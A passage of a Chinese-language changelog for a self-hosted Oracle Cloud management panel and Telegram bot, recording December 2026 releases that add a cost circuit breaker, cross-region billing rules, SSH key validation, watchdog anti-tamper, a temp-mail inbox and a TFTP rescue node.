- **卡片系统版本一致**：前端 norm() 此前丢弃后端返回的 osVersion，卡片系统版本永远“未检测”，详情却能看到；现卡片正常显示，详情检测到的 CPU/OS 写回卡片列表数据，列表后台补检测同时补 CPU 与 OS，三处读同一缓存（cpu_models.json / os_versions.json，机器人详情同源）。
- **升版到 v2.43.28**：VERSION、README 双语、MBOT_PINNED_TAG 三处同步。
- **测试**：新增 test_dns_sync_after_change_ip（全 Zone 同步保留橙云/TTL、部分失败可重试、无记录/未配置、覆盖保留橙云、卡片 OS 一致性）。

## [2.43.27] - 2026-12-12

本版是修订版（修订号 +1）：存量代码审计第二模块（DD 与密码规则）修复，经 PR 过 CodeRabbit 审查。注：z 原定 v2.43.27 的 patch 顺延为 v2.43.28。

- **SSH 公钥真解析**：validate_ssh_public_key 此前只看前缀与 base64 形状，伪造 blob（类型字段与声明不一致、字段截断、ecdsa 点不在曲线上、RSA mpint 非法）也能通过并被当作用户公钥，进而可能误关密码登录；现按 SSH wire format 逐字段真解析校验（ed25519/ecdsa/sk-*/rsa 全类型），伪造公钥一律拒绝。公钥身份按（类型, blob）判定、忽略注释，去重与 guard 扣除都走同一身份。
- **guard 公钥扣除**：guard 公钥改注释后此前会被当成用户自备公钥，密码规则误判可关密码登录；现 payload 组装、DD 初始化、CPU 策略三处都按身份从 user_keys 扣除 guard，改注释也扣得掉。keys 文件收录 ecdsa/sk-* 公钥，不再静默丢弃。
- **DD 安全回退与保护**：grub 引导失败分支回退到原系统入口，不再砖机；受保护名单未配置时一键 DD fail-closed（明确区分“未配置”与“配置为空”）；Debian 13 判定修点版本与 inactive 子串误判。
- **DD 取消接线**：stop_event 真正传入 DD 流程，取消发 dd_cancelled 事件，不再误报超时；SSH 端口试探顺序统一走 ssh_ports_to_try（记录端口 → 默认端口 → 22）。
- **升版到 v2.43.27**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处同步；MBOT_PINNED_COMMIT 已填 v2.43.26 tag 的真实 commit c87ea7e6。顺带修正 README 版本断言与实际文案格式不一致（此前断言的文案 README 里不存在）。
- **测试**：新增 test_dd_audit_hardening（wire format 真解析、guard 扣除、ecdsa/sk 收录、Debian 13 判定、grub 回退、保护 fail-closed、取消事件），更新 DD/建机密钥/机器人/CPU 策略/救援/计划/API 相关断言；DD 相关 472 项测试通过。

## [2.43.26] - 2026-12-12

本版是修订版（修订号 +1）：存量代码审计第一模块（成本熔断/账单预警）修复，经 PR 过 CodeRabbit 审查。注：z 原定 v2.43.26 的 patch 顺延为 v2.43.27。

- **非有限金额校验**：阈值 NaN 此前能穿过范围检查（NaN 比较恒假），存量配置归一化后阈值变 NaN、熔断静默失效；现阈值拒绝 bool/NaN/Infinity，存量 NaN 阈值回退默认值。消费金额异常（布尔/NaN/Infinity）按查消费失败处理，只报警不动作、不写异常金额。账单月度金额严格校验：异常项让整账号查询失败，不再折算成 0 或部分合计误判；每日/汇总展示回退不变。
- **实例详情弹窗修复**：底部按钮行全宽度换行（此前仅 ≤640px，641–900px 溢出裁切），详情弹窗 560px；详情接口不再同步 SSH 探查 CPU/OS/IPv6，缓存立即返回 + 后台补检测；前端先渲染列表已知字段，SSH 端口格重置防串台并行加载记录端口，未记录空占位不误填，失败保留弹窗。
- **升版到 v2.43.26**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处同步。
- **测试**：新增 NaN/Infinity/布尔阈值拒绝、存量 NaN 回退、异常消费金额不动作测试。

## [2.43.25] - 2026-12-12

本版是修订版（修订号 +1）：新增收信邮箱功能，融合 cloudflare_temp_email。注：z 原定 v2.43.25 的 patch 顺延为 v2.43.26。本次推 GitHub 主分支、打 tag v2.43.25 并部署到 .160；部署不改成本熔断测试配置、不动首尔测试机。

- **收信邮箱（面板 + 机器人菜单 53）**：对接自部署的 cloudflare_temp_email Worker 管理员 API。面板「收信邮箱」页配置 Worker 地址、管理员密码（存 tgbot/data/inbox.json 0600，面板与机器人共用，永不回显）、收信域名列表与新邮件通知开关；随机生成收件地址（一键复制）、查看最近邮件、验证码自动识别展示（一键复制）、删除邮件/地址。机器人菜单 53 同步：生成地址、最近邮件、地址列表删除、通知开关，地址与验证码以代码块发送可点按复制，并附二维码图片扫码复制；面板生成地址与验证码旁同样显示二维码，Bark 推送带 copy 字段长按复制验证码。
- **新邮件通知**：机器人每 60 秒轮询，开启通知后新邮件经 TG + Bark 双通道推送，验证码优先置于标题；首次开启只记水位不刷屏。Worker 侧若已自带推送，可关闭此开关避免重复。
- **通用与脱敏**：不写死任何域名、Worker 地址或密码，配置区占位符；未配置时面板与机器人降级提示、不报错。一键部署 Worker 向导本版未做，先 API 对接（Worker 部署见 cloudflare_temp_email 项目），向导列为后续。
- **升版到 v2.43.25**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处同步；MBOT_PINNED_COMMIT 已填 v2.43.25 tag 的真实 commit a43599e0。
- **测试**：新增核心客户端（配置 0600/脱敏、验证码提取、邮件解析、轮询水位）、Web 路由（未登录 401、配置不回显密码、未配置降级、SSRF 拒绝）、机器人菜单 53（dispatch、生成、删除确认、通知推送）测试；菜单计数断言 51→52。

## [2.43.24] - 2026-12-12

本版是修订版（修订号 +1）：文档版，新增 Telegram Bug 上报交流群并把邀请链接挂到 README 中英双语顶部。注：z 原定 v2.43.24 的 patch 顺延为 v2.43.25。本次推 GitHub 主分支、打 tag v2.43.24 并部署到 .160；部署不改成本熔断测试配置、不动首尔测试机。

- **Telegram Bug 上报交流群**：群「M_Bot Bug 上报交流群」邀请链接 https://t.me/+Ib1nbvfaC_wzN2Q5 已挂到 README.md 与 md/en/README.md 顶部版本行下；提 bug 请附版本号、复现步骤与相关日志，并先脱敏（不要发 Token、私钥、密码、真实 IP/OCID）。
- **升版到 v2.43.24**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处同步；MBOT_PINNED_COMMIT 为 v2.43.23 tag 的真实 commit 8194285c。

## [2.43.23] - 2026-12-12

本版是修订版（修订号 +1）：修正跨区计费判定口径并补熔断每轮检查日志。注：z 原定 v2.43.23 的 patch 顺延为 v2.43.24。本次推 GitHub 主分支、打 tag v2.43.23 并部署到 .160；部署不改成本熔断测试配置、不动首尔测试机。

- **跨区计费口径修正（账单实证）**：首尔跨区 A1 1c6g 运行数小时，Usage 只有 Block Storage 约 0.0037 SGD/时、计算/内存费一条没有；社区实测一致。A1 计算免费额度按租户总量算（含跨区，沿用现有 4 OCPU / 24GB 配额配置，不写死新账号额度覆盖老账号）：总量在额度内跨区机计算免费、只收非 home 区启动盘硬盘费，总量超额度时超额部分计算+硬盘都收费。v2.43.19 把跨区 A1/E2 直接判付费且不占配额、理由“Always Free 不适用”过严且不准，本版按创建时间先后在租户总量内分配额度，理由改准为“跨区：计算在免费额度内免费，只收硬盘费”/“跨区且超免费总量，计算+硬盘收费”，中英双语，详情/卡片/机器人与通知一致。
- **跨区机仍优先处理**：跨区机有硬盘费，账单预警仍记付费运行中、成本熔断仍排止损第一优先，绝不判免费逃过熔断。额度内跨区机降配不省计算费，熔断跳过其降配、直接进删除/停机步止硬盘费；删除跨区机释放的租户额度计入后续 home 机判定，避免多删。E2.1.Micro 跨区证据不足，保持保守付费判定并注明不确定，不凭猜放行。
- **熔断每轮检查日志**：此前非触发轮次只更新上次检查时间、bot 日志不记金额，事后无法逐轮复盘。本版每轮每账号记录 MTD/阈值/结果/动作（未超阈值、超阈值未触发原因、触发动作计数、查消费失败），保留最近 200 条，网页本月消费页触发记录下展示最近 30 条，日志同步记录。
- **升版到 v2.43.23**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处同步；MBOT_PINNED_COMMIT 为 v2.43.22 tag 的真实 commit 7f69f9df。
- **测试**：新增跨区额度内只收硬盘费且仍优先删除/跳过降配、跨区超总量计算+硬盘收费并降配、home 额度内免费不变、E2 跨区保守文案、熔断未超/触发两类检查日志；更新账单与熔断旧跨区断言到租户总量口径。

## [2.43.22] - 2026-12-12

本版是修订版（修订号 +1）：修复巡检端口误报并补 SSH 端口显示。注：z 原定 v2.43.22 的 patch 顺延为 v2.43.23。本次推 GitHub 主分支、打 tag v2.43.22 并部署到 .160；部署不改成本熔断测试配置、不动首尔测试机。

- **巡检端口通用修复（公开版不写死任何人的端口）**：每位用户改的自定义 SSH 端口只活在自己的凭据记录里，公开默认仍是 16789。端口试探顺序统一为“凭据记录端口 → 公开默认端口 → 22”；建机/DD/初始化完成时实际端口自动写入记录，补密码等不传端口的保存不再把记录端口覆盖成空；看门狗安装/巡检/CPU 检测/网页 SSH 任一路径连接成功后，实际端口与记录不一致或记录缺失时自动回填。记录缺失且默认/22 都不通时失败原因明确提示“未记录 SSH 端口，请在实例详情设置”，不盲扫端口段。根因是存量机器凭据记录缺端口时面板只试默认端口与 22、永不试用户自定义端口，巡检重装超时误报。
- **SSH 端口号三处显示**：实例详情、实例卡片、机器人流量页都显示 SSH 端口号（记录端口优先，缺失显示未记录），详情里可编辑保存，中英双语；显示值与实际连接试探一致。
- **巡检失败冷却**：同一机器同原因 1 小时内只报一次，避免每小时刷屏；不可达机器跳过自动重装只记日志。
- **通知区域标注**：开机/付费/巡检报警通知同时显示账号与实例实际区域，跨区明确标注账号 home 区与实例区域，避免账号名（home 区城市名）被误读为建错区。
- **存量网络审计**：巡检探针检测 `inet dhcp + inet6 static` 组合或 networking failed + dhcpcd 不在，报警并在详情/机器人提供一键改 `inet6 auto`（改前备份、通畅优先不保静态）；双静态机器无租约不误报。安装看门狗时清理旧 `oracle_traffic_ultimate.py` cron，避免重复跑。
- **升版到 v2.43.22**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处同步；MBOT_PINNED_COMMIT 为 v2.43.21 tag 的真实 commit b5e3fce5。
- **测试**：新增覆盖记录端口优先、成功回填、保存不冲端口、缺失提示、报警冷却、跨区文案、静态冲突审计/双静态不误报、一键修复命令、旧 cron 清理、端口显示与编辑保存。

## [2.43.21] - 2026-12-12

本版是修订版（修订号 +1）：修复新机器看门狗主机密钥卡手动确认、建完显示未安装，并补定时任务防篡改与守护密钥独立生成。注：z 原定 v2.43.21 的 patch 顺延为 v2.43.22。本次推 GitHub 主分支、打 tag v2.43.21 并部署到 .160；同时带上 v2.43.20 发版后 staging 里未推送的 MBOT_PINNED_COMMIT 填入（d3c01328，v2.43.20 tag 的真实 commit，7 文件）。部署不改成本熔断配置。

- **看门狗主机密钥自动确认**：守护路径（看门狗/安全守护/CPU 检测）对未知主机密钥自动确认并记录指纹（TOFU），之后连接自动比对，不再卡手动确认；已记录密钥发生变化、或与登记的预期指纹不一致时仍阻断并报警，绝不自动放行变更。手动网页 SSH 的确认框保留。根因是看门狗 SSH 共用手动确认策略且新机没登记预期指纹，首尔跨区新机第一次状态检测就被未知密钥阻断。
- **新建实例自动安装看门狗**：网页/机器人建机成功后后台自动安装并开启流量看门狗（含安全守护），跨区新机器同样适用；DD 机器等初始化完成后装、初始化失败也尝试，SSH 未就绪自动重试。安装失败持久化真实原因并 TG+Bark 通知，实例详情、实例卡片、机器人流量页三处状态一致、中英双语（自动安装中/已开启/失败原因）。根因是普通新建成功路径从没接自动安装，只有 DD 安全加固才装。
- **定时任务防篡改自愈**：流量看门狗与安全守护各有 cron + systemd timer 双触发（错开分钟），任一触发运行时检查并自动恢复另一条（cron 条目被删/被改就重写，timer 被禁用就重新 enable，单元被改重写官方内容）；脚本文件与安装基线哈希比对，被改立即从只读备份恢复官方内容（恢复前验备份哈希，不从被篡改文件自我复制）；恢复动作加密 Bark 报警说明疑似篡改（同签名 1 小时冷却防刷屏）。面板/机器人每小时巡检全部账号/区域实例的 cron/timer/脚本哈希，缺失/异常报警并自动一键重装（用户主动关闭、受保护实例跳过，密钥变更阻断报警）。systemd 不可用时降级为 cron + 面板巡检并明确记录，不假装双触发。原有 crontab/systemd 基线变更报警保留。
- **守护密钥每套安装独立生成**：仓库不含任何私钥；安装/首次启动时若守护密钥不存在，在本机生成独有的 ed25519 密钥对（私钥 600、目录 700），已存在绝不覆盖；面板详情与机器人流量页明确显示守护密钥已配置状态。Bark 密钥同样是各用户自己的。
- **CPU 型号检测一并修复**：CPU/OS 检测走与看门狗相同的自动主机密钥确认，新建后自动检测、不依赖手动网页 SSH 确认；连接端口按“凭据记录端口 → 默认端口 → 22”试探，存量自定义端口机器与新机器默认端口 16789 都能检（此前用全局端口，只听自定义端口的机器检测全失败）；检测失败显示真实原因（连不上/密钥变更/命令失败）不再只显示未知，成功后详情、卡片、机器人三处一致、中英双语；A1 卡片显示真实型号并标注配额内免费，不再只显示免费字样。
- **升版到 v2.43.21**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.21；MBOT_PINNED_COMMIT 已填 v2.43.20 tag 的真实 commit d3c013280548906c141e67c6f3be30323115dd7d（随本版推送）。
- **测试与真机验证**：新增测试覆盖未知密钥自动记录、手动路径仍阻断、预期指纹不一致阻断、新建后自动安装（含跨区）、安装失败状态与原因显示、密钥变更快速失败、巡检发现 cron 缺失/脚本篡改、删 cron 后 timer 路径恢复、禁用 timer 后 cron 路径恢复、脚本被改恢复、systemd 不可用降级、守护密钥生成/不覆盖/权限、CPU 记录端口优先/失败原因显示/机器人详情 CPU 错误。不新建实例做测试；部署后验证首尔测试机看门狗状态（自动确认+自动安装或真实失败原因），不手动删/停首尔机、不改成本熔断测试配置。测试前后查免费额度。本机串行全量 5725 项：3 项为已知脱敏基线失败、4 项跳过，环境错误单独复测；变更文件脱敏扫描 0 新增命中。

## [2.43.20] - 2026-12-11

本版是修订版（修订号 +1）：成本熔断检查频率新增“每 2 小时”档。注：z 原定 v2.43.20 的 patch 顺延为 v2.43.21。本次推 GitHub 主分支、打 tag v2.43.20 并部署到 .160；同时带上 v2.43.19 发版后 staging 里未推送的 MBOT_PINNED_COMMIT 填入（52e533d8，v2.43.19 tag 的真实 commit，7 文件）。

- **每 2 小时检查档**：账单数据延迟约 1–2 小时，用户原每 6 小时一查，想有中间档。检查频率选项变为每小时 / 每 2 小时 / 每 6 小时 / 每天（默认仍每小时，旧配置值兼容）：网页本月消费页成本熔断卡片下拉（每 2 小时位于每小时与每 6 小时之间）、机器人菜单 52 点按循环、后端校验与频率门控（2 小时 = 7200 秒）全部支持，中英双语。非法频率值仍拒绝。
- **升版到 v2.43.20**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.20；MBOT_PINNED_COMMIT 已填 v2.43.19 tag 的真实 commit 52e533d80ef8a1b0dfe48f93dc71c06573e24dd1（随本版推送）。
- **测试与真机验证**：新增每 2 小时档测试（档位顺序、保存/读回、7200 秒门控边界、面板下拉与双语文案、非法值拒绝）。不新建实例、不真降/停/删现有实例；部署后生产成本熔断检查频率切为每 2 小时，其余正式止损配置不变，改前备份并逐字段读回验证，不手动触发检查。本机串行全量 5703 项：3 项为已知脱敏基线失败、4 项跳过，2 项环境/测试隔离错误单独复测通过，无新增失败；变更文件脱敏扫描 0 新增命中。

## [2.43.19] - 2026-12-11

本版是修订版（修订号 +1）：修复账单预警与成本熔断的跨区免费判定盲区。注：z 原定 v2.43.19 的 patch 顺延为 v2.43.20。本次推 GitHub 主分支、打 tag v2.43.19 并部署到 .160；同时带上 v2.43.18 发版后 staging 里未推送的 MBOT_PINNED_COMMIT 填入（2b894683，v2.43.18 tag 的真实 commit，7 文件）。

- **跨区判定修复**：Always Free 只在账号 home 区免费。此前账单预警与成本熔断虽扫全部订阅区域、费用增加能报警，但免费/付费判定不看区域，非 home 区开的 A1.Flex / E2.1.Micro 实际收费却可能被判免费。本版判定加 home 区（取 profile 配置的 region）：实例区域不是 home 区时 A1/E2 直接记付费，理由写明“非 home 区，Always Free 不适用，实际收费”，且不占用 home 区免费额度配额（A1 4 核/24GB、E2 2 台只统计 home 区实例）；home 区判定逻辑不变。拿不到 home 区时 A1/E2 记判定不明，只报警、绝不自动停/删（非免费规格仍按付费）。
- **账单预警**：跨区 A1/E2 记付费运行中，定时检查按现有付费实例逻辑自动停机（保护名单豁免），告警带区域与非 home 区原因；网页手动检查仍只查不动作。免费额度超限统计只算 home 区。
- **成本熔断与跨区优先删除**：`classify_instances` 接受 home_region，跨区 A1/E2 记付费、成为止损合格目标。删除/停机目标排序改为跨区付费机器最前（不论创建时间新旧都优先于 home 区机器，跨区组内最新优先），之后 home 区付费/超额（最新优先），含免费范围的免费机器最后；保护机仍最后只降配、不删不停，保护名单永远豁免。跨区 A1 先降到最低 1 核/6GB 后仍收费，不会只降配就结束，删除/停机步第一个处理它；记录与通知写明跨区优先删除原因，网页触发记录与机器人文案同步、中英双语。
- **升版到 v2.43.19**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.19；MBOT_PINNED_COMMIT 已填 v2.43.18 tag 的真实 commit 2b894683fc4986b15652fba89f3cc73903dc7f40（随本版推送）。
- **测试与真机验证**：新增跨区判定测试（跨区 A1/E2 记付费且不占 home 配额、home 区判定不变、home 区缺失记判定不明、账单预警跨区自动停与保护名单豁免/手动只查、成本熔断跨区旧机器优先于 home 区新付费机器删除、跨区组内最新优先、保护名单跨区机器仍豁免、降配后仍收费进删除步）。不新建实例、不真停/删/降现有实例；部署后只读核对面板版本与账单预警/成本熔断卡片，生产成本熔断配置不被改动。本机串行全量 5702 项：3 项为已知脱敏基线失败、4 项跳过，1 项测试 HOME 目录环境错误单独复测通过，无新增失败；变更文件脱敏扫描 0 新增命中。

## [2.43.18] - 2026-12-11

本版是修订版（修订号 +1）：网页本月消费页补账单预警与每日报告展示，bot 端与网页版同一份状态。注：z 原定 v2.43.18 的 patch 顺延为 v2.43.19；其中“日报 Web 开关”一项已由本版实现，z 应用 patch 时跳过该项。本次推 GitHub 主分支、打 tag v2.43.18 并部署到 .160；同时带上 v2.43.17 发版后 staging 里未推送的 MBOT_PINNED_COMMIT 填入（55493555，v2.43.17 tag 的真实 commit，7 文件）。

- **账单预警卡片**：本月消费页新增“账单预警”卡片，显示每天北京时间 08:00 自动检查的上次检查时间、三账号本月费用、较上次变化、SGD 1.00 预算与正常/告警/检查失败状态，并列最近 50 条告警记录（费用新增、自动停付费实例、停机失败、免费额度超限、检查失败）。后端复用 `tgbot/billing.py` 现有检查逻辑，账号快照与告警历史写入原 `billing_state.json` 的 `_meta`，兼容只有费用/检查时间的旧文件（无历史时显示暂无记录）。“立即检查（只查不动作）”只刷新状态与记录，绝不停付费实例，界面明示；定时任务行为不变，仍自动停付费实例并 TG + Bark 双通道通知。
- **每日报告卡片与共享开关**：新增 `tgbot/daily_report.py`，开关、Telegram chat_id、最近发送报告与网页预览落共享文件 `daily_report.json`（0600）。网页本月消费页可开关、看 08:00 发送时间、通知目标是否已记录、最新报告/预览，并可生成预览（不发送、不改开关）；机器人菜单 29 改读同一份状态，网页与机器人切换后两边一致。旧 `bot_data["daily_report"]` 首次读取自动迁移，不丢开关与 chat_id；正式写入后以共享文件为准，网页关掉不会被旧镜像复活。接口不回显 chat_id。
- **后端接口**：新增 `GET /api/billing-report`、`POST /api/billing-report/check`、`GET/PUT /api/daily-report`、`POST /api/daily-report/preview`，鉴权与现有本月消费接口一致；中英双语、窄屏布局与现有卡片一致。
- **升版到 v2.43.18**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.18；MBOT_PINNED_COMMIT 已填 v2.43.17 tag 的真实 commit 5549355559e3756b18bf65240216e4b5fa5dacc6（随本版推送）。
- **测试与真机验证**：新增 `tests/test_billing_daily_report_web.py`（旧状态兼容、告警历史上限、手动只查不动作、失败保留费用基准、每日报告迁移与 web/bot 双向同步、网页 API 鉴权/开关/预览、页面卡片）；真机验证不真停实例、不改成本熔断配置，每日报告开关验证后恢复原状态。本机串行全量 5689 项：3 项为已知脱敏基线失败、2 项跳过，1 项测试 HOME 目录不存在的环境错误单独复测通过，无新增失败；变更文件脱敏扫描 0 新增命中。

## [2.43.17] - 2026-12-11

本版是修订版（修订号 +1）：成本熔断加止损顺序、跨天持续执行与保护机最后降配。注：z 原定 v2.43.17 的 patch 顺延为 v2.43.18。本次推 GitHub 主分支、打 tag v2.43.17 并部署到 .160；同时带上 v2.43.16 发版后 staging 里未推送的 MBOT_PINNED_COMMIT 填入（7abfc282，v2.43.16 tag 的真实 commit，7 文件）。

- **默认先降配、仍超额则删除最新机器**：成本熔断止损顺序可选项为先降配后删除（用户定，默认）/ 先降配后停机（只停不删）/ 直接停机 / 只降配不停止，网页本月消费页卡片与机器人菜单 52 同步、中英双语、同一份配置。总开关仍默认关，开启须确认且明确警告默认顺序会删机。A1.Flex 付费/超额实例最新优先降配到免费额度内或最低 1 核/6GB（复用 A1 批量降配重试执行器，运行中降配会重启并通知）；降配后按规格算已回免费额度内就停，不删。仍超额才终止合格范围内最新建立的机器，从新到旧删到回免费额度内为止，不多删。E2 超台数、非 Flex 付费等不能降配的跳过降配步，仍超则按顺序处理最新机器。判定不明只报警。
- **跨天持续执行、识别新机器**：熔断开启后按检查频率持续监控，每轮重新列当前实例并按创建时间倒序识别最新合格机器，包括上一轮之后新建的机器。金额仍超阈值、比上轮又增加或出现新机器时再跑一轮止损；旧 24 小时冷却改为 10 分钟同周期防抖，只防同一检查周期抖动重复动作，不挡第二天继续删除。金额回阈值内、规格回免费额度内或无合格机器时停；每轮每步 TG + Bark 双通道通知，记录含轮次、当时消费、降配规格变化与删除/停机机器。
- **保护机最后降配（默认开，可关）**：保护机器是最后底线。非保护机器降配+删除都用尽、金额仍超阈值时，降配保护 A1 向最低 1 核/6GB（最新保护机优先，重启并最高优先级通知）；保护机器永不删除、永不停机。降到最低仍超额只报警并记录已到底线。UI 明确警告会降配主力机（如 4 核/24GB 降下去影响性能并重启），开启/切换须单独确认；判定不明不降保护机，非保护删除已回额度时本轮不立刻降主力机。旧版已开启且无新字段的配置升级后保持只停不删、保护机不降，用户确认后才切换新默认，避免静默删机。
- **升版到 v2.43.17**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.17；MBOT_PINNED_COMMIT 已填 v2.43.16 tag 的真实 commit 7abfc282962031f8f6c4ebfce04b95f61d5356fd（随本版推送）。
- **测试与真机验证**：成本熔断定向测试扩到 37 项（顺序选项与删机确认、降配优先、最新优先、删到额度内、只停不删、跨天金额增加识别新机器继续删、同周期防抖、保护机最后只降不删不停、选项关不降、最低底线只报警）。真机验证绝不真降/真删现有实例，用只报警/只降配档与低阈值验证零误动作，验证后恢复默认关；删除与保护机降配逻辑由单元测试覆盖。本机串行全量 5677 项：3 项为已知脱敏基线失败、4 项跳过，无新增失败；变更文件脱敏扫描 0 新增命中。

## [2.43.16] - 2026-12-11

本版是修订版（修订号 +1）：新增成本熔断（金额止损）。注：z 原定 v2.43.16 的 patch 顺延为 v2.43.17。本次推 GitHub 主分支、打 tag v2.43.16 并部署到 .160；同时带上 v2.43.15 发版后 staging 里未推送的 MBOT_PINNED_COMMIT 填入（a34dc9f8，v2.43.15 tag 的真实 commit，7 文件）与低权账单策略模板补 `inspect invoices` 的更正。

- **成本熔断（金额止损）**：新增 `tgbot/cost_guard.py` + 网页本月消费页“成本熔断”卡片（`GET/PUT /api/cost-guard`、`POST /api/cost-guard/check`）+ 机器人菜单 52。消费超过每账号月度阈值（默认 1.00 SGD、可分别设）时 TG + Bark 双通道报警，并按所选动作优雅停机止损（STOP，绝不终止/删机）。总开关默认关，开启须确认；检查复用机器人 10 分钟 job 按频率门控。
- **三条硬限制都做成可选项**：①成本数据延迟 → 检查频率可选每小时 / 每 6 小时 / 每天（默认每小时）；②停机只停计算费 → 止损深度可选释放未绑定的保留 IP、删除多余孤儿启动盘（各自单独勾选 + 二次确认，默认关；删盘只删未挂载孤儿盘且仅删到 200GB 免费额度内，已绑 IP 永不删）；③A1 容量风险 → 停机范围默认只停付费/超免费额度实例，含免费实例须二次确认容量风险；保护名单（OCID/显示名/公网 IP，网页维护）+ 服务端主力机 IP 环境变量永不自动停。
- **付费判定保守**：非免费规格记付费；A1 按创建时间占用 4 OCPU/24GB 免费额度、放不进的记超额；E2 前 2 台免费、其余超额。规格/创建时间缺失或公网 IP 查不到（保护名单核对不了）时判定不明，只报警绝不自动停。触发后每账号 24 小时冷却；触发记录（停了哪些、为什么、当时消费）在本月消费页可查。
- **升版到 v2.43.16**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.16；MBOT_PINNED_COMMIT 已填 v2.43.15 tag 的真实 commit a34dc9f8f8612ef47d229277daf6d54826740391（随本版推送）。
- **测试与真机验证**：新增 `tests/test_cost_guard.py` 21 项（确认门控、付费判定、保护名单、止损深度、冷却/频率）；菜单计数/状态断言同步（菜单 52）。全量本地 5661 项、约 847 秒，5 失败中 3 个为已知脱敏基线、2 个菜单状态断言已同步修掉并复测通过，0 新增失败，2 跳过；脱敏扫描变更文件 0 新增命中。真机验证：三账号当前无付费/超额运行中实例（全部免费判定），故在 .160 用极低阈值触发验证报警、记录与“只停付费范围下零误停”，停机动作本身由单元测试覆盖；验证后恢复默认关闭。

## [2.43.15] - 2026-12-11

本版是修订版（修订号 +1）：修复月度消费页发票区一直显示“发票接口不可用”。根因是旧代码误调不存在的 `usage-api invoice list`；真实发票接口在 OSP Gateway。注：z 原定 v2.43.15 的 patch 顺延为 v2.43.16。本次推 GitHub 主分支、打 tag v2.43.15 并部署到 .160。

- **发票接口接通 OSP Gateway**：`tgbot/billing.fetch_invoices` 改调 `oci osp-gateway invoice-service invoice list --osp-home-region <home region> --compartment-id <tenancy OCID>`（Python SDK 对应 `oci.osp_gateway.InvoiceServiceClient.list_invoices`），近 6 个月、按发票日期倒序、最多 50 条；`oci/client.py` 的 CLI 参数白名单补 `--osp-home-region`、`--time-invoice-start/end`、`--sort-by/order`。
- **真实字段映射**：按真实返回读取 `invoice-number`、`time-invoice`、`invoice-amount`、`invoice-amount-due`、`invoice-status`、`is-paid`，`currency` 为含 `currency-code` 的对象；`CLOSED` 且应付余额为 0 不误报未缴，`OPEN`/`PAST_DUE` 或未关闭且有应付余额标未缴。生产低权 `api_user` 需在三租户 `Billing_Read_Policy` 各补最小权限 `Allow group Group_for_Api_used to inspect invoices in tenancy`，补后三账号均真机调通；低权账单策略模板同步补这条。
- **面板与机器人同步**：Web 发票区显示真实发票；机器人菜单 47“本月消费”同步显示近 6 个月发票（无发票/接口不可用也有明确文案，中英双语）。
- **升版到 v2.43.15**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.15；MBOT_PINNED_COMMIT 仍填 v2.43.14 tag 的真实 commit c41ec1548607f3af895ca2ef6d9febbbad9acb94（v2.43.15 tag 推送后填入）。
- **测试与真机验证**：发票/月度消费定向测试更新为 OSP Gateway 真实字段；本机用三账号真实只读调用验证（新加坡与圣何塞各返回 1 条近 6 个月发票、芝加哥返回 0 条且接口可用）；全量本地 5640 项、约 857 秒，3 失败为已知脱敏基线，1 个环境错误（测试 HOME 目录不存在致 sqlite 打不开）单独复测通过，2 跳过；.160 部署后验证发票区。

## [2.43.14] - 2026-12-11

本版是修订版（修订号 +1）：TFTP 救砖节点可开关、`/oci` 的 Azure 上传路径删除、console-open 不幂等修复，并收纳 v2.43.13 之后已在 staging 里的改动（A1 降配双通道文案、E2 永久免费徽章、防火墙来源四选一、机器人菜单 48/49/50、TG 多云菜单去掉、邮件 3 个 bug 修复、IAM 权限补齐）。本次推 GitHub 主分支、打 tag v2.43.14 并部署到 .160。

- **TFTP 救砖节点可开关**：新增 `oci/tftp_server.py`（本机 TFTP 服务，只供救砖文件 `netboot.xyz.efi` / `netboot.xyz-arm64.efi`，UDP 69 无认证、到期自动关）+ `web/routes/tftp.py`（开启/关闭/状态接口）+ 救机页“`TFTP 救砖节点（本机，不常驻）`”卡片（自动关分钟数 5–480、允许来源：面板本机出口 IP / 全部 / 本机 / IP 段自定义）。开启后半自动救砖与 Netboot 向导才能用本机当 TFTP 节点；机器人端新增菜单 51。新增 `tests/test_tftp_server.py` 43 项全过。注意：TFTP 的 EFI Shell 真机下载与完整半自动救砖联动仍需测试实例验证，本版只做通路验证。
- **`/oci` 的 Azure 上传路径删除**：`/oci` 配置上传不再接受 `[azure]` 段，出现即直接拒绝（`tgbot/handlers_client.py`）；`/help` 文案里残留的“`/azure — Azure 云管理`”两行 stale 引用一并清理。TG 多云菜单（AWS/GCP/Azure/DO/SolusVM/VirtFusion）已去掉，`clouds/` 包保留。
- **TFTP 的 UFW 规则漏放行修复**：面板 web 服务的 PATH 里没有 `/usr/sbin`，`shutil.which("ufw")` 找不到已装的 ufw，`_ufw_status_active()` 误判“状态未知”、69/udp 规则根本没加上（.160 实测：UFW 明明 active，节点照常开，但拉文件直接超时）。`_ufw_bin()` 先查 PATH 再回退 `/usr/sbin/ufw` 与 `/sbin/ufw`；新增 5 项回归测试（TFTP 测试共 48 项）。
- **console-open 不幂等修复**：`POST /api/rescue/console-open` 建好 OCI 控制台连接后、会话又没接通（409 主机密钥 / 401 认证 / 502 连不上 / 其它异常）时，立即尽力删掉刚建的连接，不再留下孤儿连接导致重试时 OCI 拒绝再建；成功返回时绝不删。新增 6 项回归测试。
